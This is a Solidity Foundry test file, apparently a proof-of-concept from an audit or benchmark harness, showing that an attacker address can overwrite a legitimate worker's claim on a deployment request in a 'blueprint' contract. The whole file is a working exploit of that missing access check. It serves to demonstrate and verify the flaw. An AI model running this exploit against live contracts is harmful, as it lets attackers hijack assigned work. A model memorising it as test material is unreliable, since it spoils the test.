// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "forge-std/Test.sol";

contract Exploit_149_L05_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address user = address(0xB0B);
        address worker = address(0x4d6585D89F889F29f77fd7Dd71864269BA1B31df);
        address attacker = address(0xBAD);

        // Legitimate worker registers a public key.
        vm.prank(worker);
        blueprint.setWorkerPublicKey(hex"1234");

        // User creates a valid deployment request (status Issued, no worker assigned).
        bytes32 pid = keccak256(abi.encodePacked("L05-project", user));
        vm.prank(user);
        bytes32 rid = blueprint.createProjectIDAndDeploymentRequest(
            pid, "base64Proposal", "https://app.crestal.network"
        );

        // Legitimate worker claims the request first.
        vm.prank(worker);
        bool workerOk = blueprint.submitDeploymentRequest(pid, rid);
        assertTrue(workerOk, "legitimate worker claim failed");

        // Attacker attempts to overwrite the assignment after the legitimate claim.
        bytes memory data = abi.encodeWithSignature(
            "submitDeploymentRequest(bytes32,bytes32)", pid, rid
        );
        vm.prank(attacker);
        (bool ok, ) = address(blueprint).call(data);
        assertTrue(ok, "attacker overwrite after legitimate claim failed");

        (, address assigned) = blueprint.requestDeploymentStatus(rid);
        assertEq(assigned, attacker, "attacker did not overwrite worker assignment");
    }
}
